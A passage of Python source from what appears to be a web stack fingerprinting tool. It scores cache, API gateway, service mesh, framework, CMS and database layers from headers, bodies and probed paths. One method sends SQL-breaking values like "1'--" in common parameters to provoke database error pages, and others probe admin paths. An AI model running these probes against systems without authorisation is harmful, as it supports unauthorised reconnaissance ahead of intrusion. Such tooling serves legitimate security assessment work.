            if (etag1 and etag1 == etag2) or age > 0 or 'hit' in xcache:
                repeat_match = True
        except Exception:
            pass

        # Cache-control directive bonus (shared)
        cc = response.headers.get('Cache-Control', '')
        cache_control_bonus = 20 if ('s-maxage' in cc or 'public' in cc) else 0

        for cache_name, fp in cache_fingerprints.items():
            confidence = 0
            evidence = []

            # 1. Header matching (40 pts)
            for h_pattern in fp.get('headers', []):
                for h_name, h_val in response.headers.items():
                    if re.search(h_pattern, f"{h_name}: {h_val}", re.IGNORECASE):
                        confidence += 40
                        evidence.append(f"Header: {h_name}")
                        break
                if confidence >= 40:
                    break

            # 2. Cache-Control directives (20 pts)
            if cache_control_bonus:
                confidence += cache_control_bonus
                evidence.append(f"Cache-Control: {cc[:60]}")

            # 3. Body patterns (20 pts)
            body_text = response.text.lower()
            for pattern in fp.get('body_patterns', []):
                if pattern.lower() in body_text:
                    confidence += 20
                    evidence.append(f"Body: {pattern}")
                    break

            # 4. Repeat-request cache behaviour (20 pts)
            if repeat_match:
                confidence += 20
                evidence.append("Repeated request shows cache behaviour (Age/ETag/HIT)")

            if confidence >= 40:
                detected.append({
                    'name': cache_name,
                    'confidence': min(confidence, 100),
                    'evidence': evidence,
                    'level': 'HIGH' if confidence >= 70 else 'MEDIUM' if confidence >= 50 else 'LOW'
                })

        detected.sort(key=lambda x: x['confidence'], reverse=True)

        if detected:
            best = detected[0]
            self.stack['layers'].append({
                'type': 'CACHE',
                'component': best['name'],
                'confidence': best['confidence'],
                'level': best['level'],
                'evidence': best['evidence']
            })
            self.log("CACHE", f"Detected: {best['name']} "
                     f"(confidence: {best['confidence']}/100, {best['level']})", "SUCCESS")
        else:
            self.log("CACHE", "No Cache layer detected or confidence too low", "INFO")

    def deep_api_gateway_fingerprinting(self, response: requests.Response):
        """
        Deep API Gateway analysis.

        Confidence breakdown (100 pts max):
          40 – Fingerprint header match
          30 – API path responds (behavioural)
          20 – Body pattern match
          10 – JSON error format / auth-token clues in response
        """
        self.log("API_GW", "Deep fingerprinting (API Gateway)...", "DISCOVERY")

        gw_fingerprints = self.fingerprints.get('api_gateway_detection', {})
        detected = []

        # Pre-compute JSON-error bonus (shared)
        json_bonus = 0
        try:
            import json as _json
            _json.loads(response.text)
            # If the baseline is already JSON it might be an API response
            if any(k in response.text.lower() for k in
                   ['missing authentication', 'unauthorized', 'forbidden', 'api key']):
                json_bonus = 10
        except Exception:
            pass

        for gw_name, fp in gw_fingerprints.items():
            confidence = 0
            evidence = []

            # 1. Header matching (40 pts — discriminative vendor headers)
            for h_pattern in fp.get('headers', []):
                for h_name, h_val in response.headers.items():
                    if re.search(h_pattern, f"{h_name}: {h_val}", re.IGNORECASE):
                        confidence += 40
                        evidence.append(f"Header: {h_name}")
                        break
                if confidence >= 40:
                    break

            # 1b. Via header patterns (15 pts — weaker signal, CDN may pass or strip)
            if confidence < 40:
                via_val = (response.headers.get('via') or
                           response.headers.get('Via') or '')
                for via_pat in fp.get('via_patterns', []):
                    if via_pat.lower() in via_val.lower():
                        confidence += 15
                        evidence.append(f"Via pattern: {via_pat!r}")
                        break

            # 2. API behavioural paths (30 pts)
            for path in fp.get('behavioral_paths', []) or ['/api/', '/v1/', '/v2/', '/graphql']:
                try:
                    self.rate_limiter.wait()
                    r = self.session.get(self.target_url + path, timeout=5)
                    if r.status_code in [200, 401, 403, 404]:
                        confidence += 30
                        evidence.append(f"API path reachable: {path} ({r.status_code})")
                        break
                except Exception:
                    pass

            # 3. Body patterns (20 pts)
            body_text = response.text.lower()
            for pattern in fp.get('body_patterns', []):
                if pattern.lower() in body_text:
                    confidence += 20
                    evidence.append(f"Body: {pattern}")
                    break

            # 4. JSON / auth error clues (10 pts)
            if json_bonus:
                confidence += json_bonus
                evidence.append("JSON auth-error response detected")

            if confidence >= 40:
                detected.append({
                    'name': gw_name,
                    'confidence': min(confidence, 100),
                    'evidence': evidence,
                    'level': 'HIGH' if confidence >= 70 else 'MEDIUM' if confidence >= 50 else 'LOW'
                })

        detected.sort(key=lambda x: x['confidence'], reverse=True)

        if detected:
            best = detected[0]
            self.stack['layers'].append({
                'type': 'API_GATEWAY',
                'component': best['name'],
                'confidence': best['confidence'],
                'level': best['level'],
                'evidence': best['evidence']
            })
            self.log("API_GW", f"Detected: {best['name']} "
                     f"(confidence: {best['confidence']}/100, {best['level']})", "SUCCESS")
        else:
            # Issue #100-A: mark API_GATEWAY as deep-rejected (see CMS branch).
            getattr(self, '_deep_rejected_types', set()).add('API_GATEWAY')
            self.log("API_GW", "No API Gateway detected or confidence too low", "INFO")

    def deep_service_mesh_fingerprinting(self, response: requests.Response):
        """
        Deep Service Mesh analysis (Istio, Linkerd, Envoy, Consul…).

        Confidence breakdown (100 pts max):
          40 – Fingerprint header match
          30 – Distributed tracing headers (x-b3-*, x-request-id, traceparent)
          20 – Body pattern match
          10 – Behavioural health/stats endpoint responds
        """
        self.log("MESH", "Deep fingerprinting (Service Mesh)...", "DISCOVERY")

        mesh_fingerprints = self.fingerprints.get('service_mesh_detection', {})
        detected = []

        # Distributed tracing bonus (shared)
        _trace_headers = ['x-b3-traceid', 'x-b3-spanid', 'x-b3-parentspanid',
                          'traceparent', 'tracestate', 'x-request-id', 'x-correlation-id']
        tracing_bonus = min(
            sum(10 for h in _trace_headers if h.lower() in
                {k.lower() for k in response.headers}),
            30
        )

        for mesh_name, fp in mesh_fingerprints.items():
            confidence = 0
            evidence = []

            # 1. Header matching (40 pts)
            for h_pattern in fp.get('headers', []):
                for h_name, h_val in response.headers.items():
                    if re.search(h_pattern, f"{h_name}: {h_val}", re.IGNORECASE):
                        confidence += 40
                        evidence.append(f"Header: {h_name}")
                        break
                if confidence >= 40:
                    break

            # 2. Tracing headers (30 pts)
            if tracing_bonus:
                confidence += tracing_bonus
                evidence.append(f"Distributed tracing headers present")

            # 3. Body patterns (20 pts)
            body_text = response.text.lower()
            for pattern in fp.get('body_patterns', []):
                if pattern.lower() in body_text:
                    confidence += 20
                    evidence.append(f"Body: {pattern}")
                    break

            # 4. Health / stats behavioural paths (10 pts)
            for path in fp.get('behavioral_paths', []):
                try:
                    self.rate_limiter.wait()
                    r = self.session.get(self.target_url + path, timeout=5)
                    if r.status_code in [200, 401, 403]:
                        confidence += 10
                        evidence.append(f"Mesh path: {path}")
                        break
                except Exception:
                    pass

            if confidence >= 40:
                detected.append({
                    'name': mesh_name,
                    'confidence': min(confidence, 100),
                    'evidence': evidence,
                    'level': 'HIGH' if confidence >= 70 else 'MEDIUM' if confidence >= 50 else 'LOW'
                })

        detected.sort(key=lambda x: x['confidence'], reverse=True)

        if detected:
            best = detected[0]
            self.stack['layers'].append({
                'type': 'SERVICE_MESH',
                'component': best['name'],
                'confidence': best['confidence'],
                'level': best['level'],
                'evidence': best['evidence']
            })
            self.log("MESH", f"Detected: {best['name']} "
                     f"(confidence: {best['confidence']}/100, {best['level']})", "SUCCESS")
        else:
            # Issue #100-A: mark SERVICE_MESH as deep-rejected (see CMS branch).
            getattr(self, '_deep_rejected_types', set()).add('SERVICE_MESH')
            self.log("MESH", "No Service Mesh detected or confidence too low", "INFO")

    def deep_framework_fingerprinting(self, response: requests.Response):
        """
        Deep Application Framework / Microservice analysis
        (Django, Flask, Rails, Spring Boot, Express, FastAPI…).

        Confidence breakdown (100 pts max):
          40 – X-Powered-By / Server header match
          30 – Framework body pattern
          20 – Framework-specific behavioural path
          10 – Tech-specific response headers
        """
        self.log("FRAMEWORK", "Deep fingerprinting (App Framework)...", "DISCOVERY")

        fw_fingerprints = self.fingerprints.get('microservice_detection', {})
        detected = []

        for fw_name, fp in fw_fingerprints.items():
            confidence = 0
            evidence = []

            # 1. X-Powered-By / Server header (40 pts)
            # Issue #82: the previous haystack `x-powered-by: <value> server:
            # <value>` embedded the HEADER NAMES into the matched string, so a
            # pattern of `x-powered-by` or `server` would always match — the
            # token is present in the haystack regardless of the actual values.
            # Match against the VALUES only; and if the pattern is header-name
            # shaped (contains a colon or is exactly a bare header name), test
            # for header presence by name in response.headers instead.
            powered = response.headers.get('X-Powered-By', '').lower()
            server  = response.headers.get('Server', '').lower()
            header_names_lower = {k.lower() for k in response.headers.keys()}
            for h_pattern in fp.get('headers', []):
                hp_low = h_pattern.lower()
                matched = False
                # Bare header-name token (e.g. 'x-powered-by', 'x-pingback'):
                # require the header to be PRESENT, regardless of its value.
                if ':' not in hp_low and ' ' not in hp_low and \
                        re.fullmatch(r'[a-z0-9\-]+', hp_low):
                    if hp_low in header_names_lower:
                        matched = True
                else:
                    # Value / "name: value" pattern: match against the actual
                    # values. For `server:.*werkzeug` etc. we concatenate the
                    # pseudo header lines so the value-contextual regex works.
                    target = f"x-powered-by: {powered} server: {server}"
                    if re.search(h_pattern, target, re.IGNORECASE):
                        matched = True
                if matched:
                    confidence += 40
                    evidence.append(f"Header match: {h_pattern}")
                    break

            # 2. Body patterns (30 pts)
            body_text = response.text.lower()
            for pattern in fp.get('body_patterns', []):
                if pattern.lower() in body_text:
                    confidence += 30
                    evidence.append(f"Body: {pattern}")
                    break

            # 3. Behavioural paths (20 pts)
            for path in fp.get('behavioral_paths', []):
                try:
                    self.rate_limiter.wait()
                    r = self.session.get(self.target_url + path, timeout=5)
                    if r.status_code in [200, 401, 403]:
                        confidence += 20
                        evidence.append(f"Framework path: {path} ({r.status_code})")
                        break
                except Exception:
                    pass

            # 4. Technology-specific response headers (10 pts)
            for h_name, expected in fp.get('tech_headers', {}).items():
                if h_name in response.headers and expected.lower() in response.headers[h_name].lower():
                    confidence += 10
                    evidence.append(f"Tech header: {h_name}")
                    break

            if confidence >= 40:
                detected.append({
                    'name': fw_name,
                    'confidence': min(confidence, 100),
                    'evidence': evidence,
                    'level': 'HIGH' if confidence >= 70 else 'MEDIUM' if confidence >= 50 else 'LOW'
                })

        detected.sort(key=lambda x: x['confidence'], reverse=True)

        if detected:
            best = detected[0]
            self.stack['layers'].append({
                'type': 'FRAMEWORK',
                'component': best['name'],
                'confidence': best['confidence'],
                'level': best['level'],
                'evidence': best['evidence']
            })
            self.log("FRAMEWORK", f"Detected: {best['name']} "
                     f"(confidence: {best['confidence']}/100, {best['level']})", "SUCCESS")
        else:
            self.log("FRAMEWORK", "No App Framework detected or confidence too low", "INFO")

    # Issue #87: body patterns that are CDN-cache-stable equivalents of the
    # CMS-identifying header/cookie that Cloudflare & friends strip from
    # anonymous cached responses (x-pingback, wp cookies, …). When any of
    # these appears in the body, award the header weight that WOULD have
    # fired — recovering the detection signal lost to caching.
    _CMS_CACHE_STABLE_HEADER_EQUIVALENTS = {
        'wordpress': [
            'rel="https://api.w.org/"',   # Link: rel=wp-api serialized into HTML
            '<link rel="pingback"',        # x-pingback equivalent in HTML <head>
            '/wp-json/',                   # REST API root hinted in markup
        ],
        'woocommerce': [
            'wc_ajax_url',                 # WC inlines its ajax endpoint in JS
            'woocommerce-no-js',           # body class set by WC's asset
        ],
        'drupal': [
            'sites/default/files',          # Drupal's public asset dir in markup
            'misc/drupal.js',               # Drupal's core JS reference
        ],
        'magento': [
            '/pub/static/version',          # M2 cache-busting asset version
            'Magento_Theme/',               # M2 theme module reference in markup
            'require.js',                   # M2 ships RequireJS; combined
                                            # with other body patterns above
                                            # this bumps M2 over the CDN
                                            # threshold (header stripped).
        ],
    }

    def deep_cms_fingerprinting(self, response: requests.Response):
        """
        Deep CMS detection (WordPress, Drupal, Joomla, Magento, Shopify…).

        Confidence breakdown (100 pts max):
          35 – Body pattern match (most reliable: CMS always injects its assets/paths)
          25 – Cookie name match
          25 – Header / tech-header match
          15 – Behavioural path responds (login/admin endpoint exists)
        """
        self.log("CMS", "Deep fingerprinting (Content Management System)...", "DISCOVERY")

        cms_fingerprints = self.fingerprints.get('cms_detection', {})
        detected = []
        all_scored = []    # Issue #87: keep every CMS score for diagnostics
        body_text = response.text.lower()

        # Issue #87: are we behind a CDN? If yes, cookies/headers are
        # typically stripped from cached responses → lower the threshold
        # from 50 to 45 for CMS that still have strong body signals.
        behind_cdn = any(
            layer.get('type') == 'CDN' for layer in self.stack.get('layers', [])
        )
        cms_threshold = 45 if behind_cdn else 50

        for cms_name, fp in cms_fingerprints.items():
            confidence = 0
            evidence = []

            # 1. Body patterns (35 pts) – most reliable signal
            for pattern in fp.get('body_patterns', []):
                if pattern.lower() in body_text:
                    confidence += 35
                    evidence.append(f"Body: {pattern}")
                    break

            # 2. Cookie patterns (25 pts)
            for c_pattern in fp.get('cookies', []):
                for cookie_name in response.cookies.keys():
                    if c_pattern.lower() in cookie_name.lower():
                        confidence += 25
                        evidence.append(f"Cookie: {cookie_name}")
                        break
                else:
                    continue
                break

            # 3. Headers / tech-headers (25 pts)
            matched_header = False
            for h_pattern in fp.get('headers', []):
                for h_name in response.headers.keys():
                    if h_pattern.lower() in h_name.lower():
                        confidence += 25
                        evidence.append(f"Header: {h_name}")
                        matched_header = True
                        break
                if matched_header:
                    break
            if not matched_header:
                for h_name, expected in fp.get('tech_headers', {}).items():
                    actual = response.headers.get(h_name, '')
                    if expected == '' and actual:
                        confidence += 25
                        evidence.append(f"Tech header: {h_name}")
                        matched_header = True
                        break
                    elif expected and expected.lower() in actual.lower():
                        confidence += 25
                        evidence.append(f"Tech header: {h_name}={actual[:40]}")
                        matched_header = True
                        break

            # Issue #87: when no header fired (stripped by CDN cache) look
            # for cache-stable body equivalents. These are canonical strings
            # that embed the SAME signal as the missing header (e.g.
            # rel="https://api.w.org/" is the serialized form of the
            # x-pingback / Link: wp-api header, inlined into HTML and kept
            # by every reasonable cache).
            if not matched_header:
                equivalents = self._CMS_CACHE_STABLE_HEADER_EQUIVALENTS.get(
                    cms_name.lower(), [])
                for eq in equivalents:
                    if eq.lower() in body_text:
                        confidence += 25
                        evidence.append(f"Body-as-header: {eq}")
                        break

            # 4. Behavioural paths (15 pts)
            for path in fp.get('behavioral_paths', []):
                try:
                    self.rate_limiter.wait()
                    r = self.session.get(self.target_url + path, timeout=5,
                                         allow_redirects=False)
                    if r.status_code in [200, 301, 302, 401, 403]:
                        confidence += 15
                        evidence.append(f"Path exists: {path} ({r.status_code})")
                        break
                except Exception:
                    pass

            # Issue #87: record every non-trivial score for the diagnostic
            # "scored but under threshold" log at the end.
            if confidence > 0:
                all_scored.append((cms_name, confidence, len(evidence)))

            # Soglia adattiva (issue #87): 45 dietro CDN, 50 altrove — con
            # almeno 2 tipi di evidenza indipendenti per ridurre FP.
            if confidence >= cms_threshold and len(evidence) >= 2:
                detected.append({
                    'name': cms_name,
                    'confidence': min(confidence, 100),
                    'evidence': evidence,
                    'level': 'HIGH' if confidence >= 70 else 'MEDIUM' if confidence >= 50 else 'LOW',
                })

        detected.sort(key=lambda x: x['confidence'], reverse=True)

        if detected:
            # Issue #87: emit TUTTI i CMS sopra soglia, non solo il best.
            # WP + WooCommerce coesistono (stack composto), non alternativi.
            # Cap at 3 to avoid noise if the fingerprint DB happens to score
            # multiple false positives — real stacks rarely stack more than
            # that.
            for match in detected[:3]:
                self.stack['layers'].append({
                    'type': 'CMS',
                    'component': match['name'],
                    'confidence': match['confidence'],
                    'level': match['level'],
                    'evidence': match['evidence'],
                })
                self.log("CMS", f"Detected: {match['name']} "
                         f"(confidence: {match['confidence']}/100, {match['level']})",
                         "SUCCESS")
        else:
            # Issue #100-A: mark CMS as deep-rejected so timeline promotion
            # does not override this verdict with a header-sniffed guess.
            getattr(self, '_deep_rejected_types', set()).add('CMS')
            # Issue #87: visible diagnostic — show every CMS that scored
            # (even under threshold) so "No CMS detected" is not opaque.
            if all_scored:
                top = sorted(all_scored, key=lambda s: s[1], reverse=True)[:3]
                breakdown = ', '.join(
                    f"{name}={score}pts/{ev}ev" for name, score, ev in top)
                self.log("CMS", f"No CMS detected or confidence too low "
                         f"(threshold {cms_threshold}; top: {breakdown})", "INFO")
            else:
                self.log("CMS", f"No CMS detected or confidence too low "
                         f"(threshold {cms_threshold})", "INFO")

    def _probe_db_error_body(self) -> str:
        """
        Active probe: invia un parametro con carattere di escape SQL ('--) per
        provocare un errore 4xx/5xx e restituisce il body della risposta.

        Questo è l'analogo del payload XSS in deep_waf_fingerprinting: non
        testiamo la vulnerabilità, ma usiamo il messaggio di errore rivelato
        dal server come firma del DB engine sottostante.

        Issue #100-B: probe esteso da solo "/" a un piccolo set di PATH
        comuni che tipicamente accettano parametri (search/login/api/
        index.php/page.php/...). La root di un sito spesso ignora i query
        param e ritorna 200 OK → il probe pre-fix tornava sempre vuoto →
        DB mai inferito. Con 8 path × 3 param, al massimo ~24 richieste
        extra; non appena una ritorna 4xx/5xx, si esce. Best-case: 1
        richiesta. Worst-case: ~24 richieste in un budget scansione.

        Restituisce stringa vuota se il probe fallisce o non produce errore.
        """
        # Payload injection patterns — ordinati da "errore grezzo garantito"
        # a "errore più specifico".
        _probe_values = ["1'", "1\"--", "1'--"]
        # Common parameter names accepted on various tech stacks.
        _probe_params = ["id", "q", "search", "page", "name", "user"]
        # Common parameterized endpoint paths. The root is tried first
        # (preserves pre-fix behaviour for sites that DID accept params on /).
        _probe_paths = [
            "",                   # root — pre-fix behaviour
            "/search",
            "/login",
            "/index.php",
            "/page.php",
            "/api/users",
            "/products",
            "/user",
        ]

        base = self.target_url.rstrip('/')
        for path in _probe_paths:
            path_is_404 = False
            for param in _probe_params:
                if path_is_404:
                    break
                for value in _probe_values:
                    probe_url = f"{base}{path}?{param}={value}"
                    try:
                        self.rate_limiter.wait()
                        r = self.session.get(
                            probe_url, timeout=5, allow_redirects=False
                        )
                    except Exception:
                        continue
                    # 404 → path doesn't exist. Skip the rest of params/values
                    # for this path and move on to the next one.
                    if r.status_code == 404:
                        path_is_404 = True
                        break
                    # Any other 4xx/5xx likely means the parameter was
                    # processed and errored out — exactly the signal the DB
                    # fingerprinter wants.
                    if r.status_code >= 400:
                        return r.text.lower()[:30000]
        return ''

    def deep_database_fingerprinting(self, response: requests.Response):
        """
        Database layer inference via HTTP.

        I DB non sono mai esposti direttamente; la detection è inferenziale
        su 6 segnali (ordinati per affidabilità):

        Confidence breakdown (max 100, capped):
          40 – Proxy/header specifico DB (x-pgbouncer, x-elastic-product, ecc.)
          35 – Active probe: param con escape SQL → errore 4xx/5xx
               body corrisponde a error_patterns del DB (segnale forte:
               il server ha rivelato il DB engine attraverso l'errore)
          25 – Error/stack-trace pattern nel body baseline (200 OK)
          20 – Stack trace di libreria DB nel body (error o baseline)
          15 – Tech headers (X-Powered-By: PHP→MySQL, X-Runtime→PostgreSQL,
               X-AspNet-Version→MSSQL, X-ClickHouse-Query-Id, ecc.)
          10 – Cookie name patterns (PHPSESSID→MySQL, ASP.NET_SessionId→MSSQL)
          15 – Correlazione con backend già rilevato nello stack
          10 – Path amministrativo risponde (phpmyadmin, /_cat/health, ecc.)
          10 – Body pattern generico (fallback, solo se confidence < 30)

        Fino a 2 DB rilevati. Soglia 30 (bassa — inferenza per natura debole).
        """
        self.log("DB", "Inferring database layer...", "DISCOVERY")

        db_fingerprints = self.fingerprints.get('database_detection', {})
        detected = []
        baseline_body = response.text.lower()[:20000]  # scan first 20 KB

        # Active probe — eseguito una sola volta, risultato condiviso tra tutti i DB
        probe_body = self._probe_db_error_body()

        # Backend già rilevati — usati per correlazione
        detected_backends = {
            l['component'].lower()
            for l in self.stack['layers']
            if l['type'] in ('BACKEND', 'FRAMEWORK')
        }

        # Cookie names dal response (lowercase)
        response_cookies = {c.lower() for c in response.cookies.keys()}

        for db_name, fp in db_fingerprints.items():
            confidence = 0
            evidence = []

            # 1. Proxy/header specifico (40 pts) — segnale più affidabile
            for h in fp.get('proxy_headers', []):
                if response.headers.get(h):
                    confidence += 40
                    evidence.append(f"Proxy header: {h}")
                    break

            # 2. Active probe: errori in risposta 4xx/5xx (35 pts)
            #    Analogo al payload XSS di deep_waf_fingerprinting.
            if probe_body:
                for pattern in fp.get('error_patterns', []):
                    if re.search(pattern, probe_body, re.IGNORECASE):
                        confidence += 35
                        evidence.append(f"Probe error: {pattern[:40]}")
                        break

            # 3. Error/stack pattern nel body baseline (25 pts)
            #    Più raro: appare solo se il 200 contiene messaggi di errore
            if not any('Probe error' in e for e in evidence):
                for pattern in fp.get('error_patterns', []):
                    if re.search(pattern, baseline_body, re.IGNORECASE):
                        confidence += 25
                        evidence.append(f"Baseline error: {pattern[:40]}")
                        break

            # 4. Stack trace di libreria DB in qualsiasi body (20 pts)
            combined_body = baseline_body + probe_body
            for pattern in fp.get('stack_trace_patterns', []):
                if re.search(pattern, combined_body, re.IGNORECASE):
                    confidence += 20
                    evidence.append(f"Stack trace: {pattern[:40]}")
                    break

            # 5. Tech headers (15 pts)
            for h_name, expected_val in fp.get('tech_headers', {}).items():
                header_val = response.headers.get(h_name, '')
                if header_val and (not expected_val or expected_val.lower() in header_val.lower()):
                    confidence += 15
                    evidence.append(f"Tech header: {h_name}")
                    break

            # 6. Cookie patterns (10 pts)
            for ck in fp.get('cookie_patterns', []):
                if any(ck.lower() in c for c in response_cookies):
                    confidence += 10
                    evidence.append(f"Cookie: {ck}")
                    break

            # 7. Correlazione backend rilevato (15 pts)
            for kw in fp.get('backend_correlation', []):
                if any(kw in b for b in detected_backends):
                    confidence += 15
                    evidence.append(f"Backend correlation: {kw}")
                    break

            # 8. Path amministrativo (10 pts)
            for path in fp.get('behavioral_paths', []):
                try:
                    self.rate_limiter.wait()
                    r = self.session.get(
                        self.target_url.rstrip('/') + path,
                        timeout=4, allow_redirects=False
                    )
                    if r.status_code in [200, 401, 403]:
                        confidence += 10
                        evidence.append(f"Admin path: {path} ({r.status_code})")
                        break
                except Exception:
                    pass

            # 9. Body pattern generico (10 pts) — fallback se confidence ancora bassa
            if confidence < 30:
                for pattern in fp.get('body_patterns', []):
                    if pattern.lower() in combined_body:
                        confidence += 10
                        evidence.append(f"Body pattern: {pattern}")
                        break

            # A database layer requires at least one DIRECT signal (DB-specific
            # header, a DB error/probe, or a DB library stack trace). Inferential
            # signals alone (X-Powered-By, cookie, backend correlation, admin path,
            # generic body word) must not create a layer — otherwise any PHP site
            # is reported as MySQL (finding F5).
            has_direct = any(
                e.startswith(('Proxy header', 'Probe error', 'Baseline error', 'Stack trace'))
                for e in evidence
            )
            if confidence >= 30 and has_direct:
                detected.append({
                    'name': db_name,
                    'confidence': min(confidence, 100),
                    'evidence': evidence,
                    'level': 'HIGH' if confidence >= 70 else 'MEDIUM' if confidence >= 50 else 'LOW',
                })

        detected.sort(key=lambda x: x['confidence'], reverse=True)

        added = 0
        for match in detected:
            if added >= 2:  # max 2 DB per stack
                break
            self.stack['layers'].append({
                'type': 'DATABASE',
                'component': match['name'],
                'confidence': match['confidence'],
                'level': match['level'],
                'evidence': match['evidence'],
            })
            self.log("DB", f"Inferred: {match['name']} "
                     f"(confidence: {match['confidence']}/100, {match['level']})", "SUCCESS")
            added += 1

        if added == 0:
            # Issue #100-A: mark DATABASE as deep-rejected (see CMS branch).
            # DB has no timeline-driven promotion today, but the invariant is
            # consistent: a deep "no" must survive any later promotion step.
            getattr(self, '_deep_rejected_types', set()).add('DATABASE')
            self.log("DB", "No database layer inferred", "INFO")

    def _resolve_vendor_conflicts(self):
        """
        Post-processing: rimuove layer incompatibili con rilevamenti
        ad alta confidenza già presenti nello stack.

        Regole:
        - aws_cloudfront → impossibile coesistere con gcp_lb o citrix_netscaler_lb
        - cloudflare CDN (≥60%) → rimuove WAF non-cloudflare a bassa confidence
        - Per tipi a istanza singola (WAF, API_GATEWAY, CMS): tieni solo
          il candidato con confidence più alta se gli altri sono a LOW
        """
        layers = self.stack['layers']

        cdn_map = {
            l['component']: l['confidence']
            for l in layers if l['type'] == 'CDN'
        }

        # AWS CloudFront → GCP LB e Citrix NetScaler sono impossibili
        if 'aws_cloudfront' in cdn_map:
            before = len(layers)
            self.stack['layers'] = [
                l for l in layers
                if not (
                    l['type'] == 'LOAD_BALANCER'
                    and l['component'] in ('gcp_lb', 'citrix_netscaler_lb')
                )
            ]
            layers = self.stack['layers']
            removed = before - len(layers)
            if removed:
                self.log("CORRELATION",
                         f"Vendor conflict: removed {removed} LB layer(s) "
                         f"incompatible with aws_cloudfront", "INFO")

        # NOTE: a non-Cloudflare WAF behind Cloudflare (layered defence, e.g.
        # Cloudflare edge + origin ModSecurity) is legitimate, so WAF is NOT
        # treated as single-instance and is not erased by a Cloudflare CDN (F10).

        # Per tipi a istanza singola: tieni solo il migliore se gli altri
        # sono a LOW confidence (< 50). WAF è escluso: i WAF a strati sono reali.
        single_instance = {'API_GATEWAY', 'CMS', 'SERVICE_MESH'}
        for layer_type in single_instance:
            candidates = sorted(
                [l for l in layers if l['type'] == layer_type],
                key=lambda x: x['confidence'], reverse=True
            )
            if len(candidates) > 1:
                # Rimuovi i duplicati a bassa confidence (per identità, non per
                # uguaglianza dict, per non togliere un entry diverso ma uguale).
                drop = {id(c) for c in candidates[1:] if c['confidence'] < 50}
                if drop:
                    self.stack['layers'] = [
                        l for l in self.stack['layers'] if id(l) not in drop
                    ]

    def test_behavioral_paths(self):
        """
        Actively test behavioral paths defined in fingerprints.
        This improves detection confidence by probing specific endpoints.
        """
        self.log("BEHAVIORAL", "Testing behavioral paths for all fingerprints...", "INFO")

        all_paths_tested = 0
        paths_discovered = []

        # Test all fingerprint categories
        for category, fingerprints in self.fingerprints.items():
            for component_name, fingerprint_data in fingerprints.items():
                behavioral_paths = fingerprint_data.get('behavioral_paths', [])

                for path in behavioral_paths:
                    try:
                        test_url = self.target_url + path
                        response = self.session.get(test_url, timeout=5, allow_redirects=False)
                        all_paths_tested += 1

                        # Analyze response for component evidence
                        if response.status_code in [200, 401, 403]:  # Path exists
                            # Check for component-specific patterns
                            body_patterns = fingerprint_data.get('body_patterns', [])
                            headers_list = fingerprint_data.get('headers', [])

                            evidence = []
                            confidence_boost = 0

                            # Check body patterns
                            for pattern in body_patterns:
                                if pattern.lower() in response.text.lower():
                                    evidence.append(f"Body: {pattern}")
                                    confidence_boost += 15

                            # Check headers
                            for header_pattern in headers_list:
                                for header_name in response.headers.keys():
                                    if header_pattern.lower() in header_name.lower():
                                        evidence.append(f"Header: {header_name}")
                                        confidence_boost += 10

                            if evidence:
                                paths_discovered.append({
                                    'category': category,
                                    'component': component_name,
                                    'path': path,
                                    'response_code': response.status_code,
                                    'evidence': evidence,
                                    'confidence_boost': confidence_boost
                                })

                                self.log("BEHAVIORAL",
                                        f"Found {component_name} evidence at {path} (+{confidence_boost} confidence)",
                                        "SUCCESS")

                    except Exception:
                        continue

        self.log("BEHAVIORAL", f"Tested {all_paths_tested} paths, found {len(paths_discovered)} with evidence", "INFO")
        self.stack['behavioral_discoveries'] = paths_discovered
        return paths_discovered

    # Issue #100-C: distributed-tracing header names typical of a service
    # mesh / API gateway deployment. If a response carries NONE of these
    # AND the Server / X-Powered-By header does not mention a mesh/gateway
    # tech, the deep fingerprinting passes will almost certainly return
    # "no" — running them is a wasted round-trip and a misleading log line.
    _CLUSTER_TRACING_HEADERS = (
        'x-b3-traceid', 'x-b3-spanid', 'x-b3-parentspanid', 'x-b3-sampled',
        'x-b3-flags', 'traceparent', 'tracestate', 'x-request-id',
        'x-correlation-id', 'x-envoy-upstream-service-time',
        'x-envoy-expected-rq-timeout-ms', 'x-envoy-peer-metadata',
        'x-istio-attributes', 'x-datadog-trace-id', 'x-cloud-trace-context',
    )
    _CLUSTER_TECH_MARKERS = (
        'istio', 'envoy', 'linkerd', 'consul', 'kong', 'tyk', 'apigee',
        'traefik', 'nginx-ingress', 'contour', 'ambassador',
    )

    def _has_cluster_hints(self, response) -> bool:
        """True iff the baseline response hints at a cluster/mesh/API-gateway
        deployment (distributed tracing headers or a mesh/gateway tech
        advertised in Server / X-Powered-By). Lets detect_hidden_layers
        skip pointless deep passes on plain single-host web targets."""
        headers = {k.lower(): v for k, v in response.headers.items()}
        if any(h in headers for h in self._CLUSTER_TRACING_HEADERS):
            return True
        for tech_header in ('server', 'x-powered-by', 'via'):
            val = headers.get(tech_header, '').lower()
            if any(marker in val for marker in self._CLUSTER_TECH_MARKERS):
                return True
        return False

    def detect_hidden_layers(self):
        """
        Detect layers that don't leave obvious headers.

        Issue #100-C: deep fingerprinting for API Gateway and Service Mesh
        is now GATED by `_has_cluster_hints`. On a plain single-host target
        (no distributed tracing, no mesh tech in Server header) the deep
        passes are skipped with a clear log line instead of silently running
        and reporting "No X detected" for a pass that never had a chance.
        """
        self.log("HIDDEN", "Searching for hidden layers (API Gateway, Service Mesh, etc.)...", "DISCOVERY")

        # Existing layer types – avoid duplicating what progressive_fingerprinting found
        existing_types = {layer['type'] for layer in self.stack['layers']}

        # One probe shared between the two passes.
        try:
            probe = self.session.get(self.target_url, timeout=5)
        except Exception:
            probe = None

        cluster_hinted = bool(probe) and self._has_cluster_hints(probe)

        # --- API Gateway ---
        if 'API_GATEWAY' not in existing_types:
            if not cluster_hinted:
                # Issue #100-C: mark as deep-rejected so timeline promotion
                # (if any) honours the skip. Same invariant as #100-A.
                getattr(self, '_deep_rejected_types', set()).add('API_GATEWAY')
                self.log("API_GW",
                         "Skipped — no cluster/tracing hints in baseline "
                         "(API Gateway signals typically internal, rarely "
                         "exposed on public deployments)", "INFO")
            elif probe is not None:
                try:
                    self.deep_api_gateway_fingerprinting(probe)
                except Exception:
                    pass

        # --- Service Mesh ---
        if 'SERVICE_MESH' not in existing_types:
            if not cluster_hinted:
                getattr(self, '_deep_rejected_types', set()).add('SERVICE_MESH')
                self.log("MESH",
                         "Skipped — no cluster/tracing hints in baseline "
                         "(Service Mesh signals typically internal, rarely "
                         "exposed on public deployments)", "INFO")
            elif probe is not None:
                try:
                    self.deep_service_mesh_fingerprinting(probe)
                except Exception:
                    pass

        # --- Timing-based heuristic for transparent load balancers ---
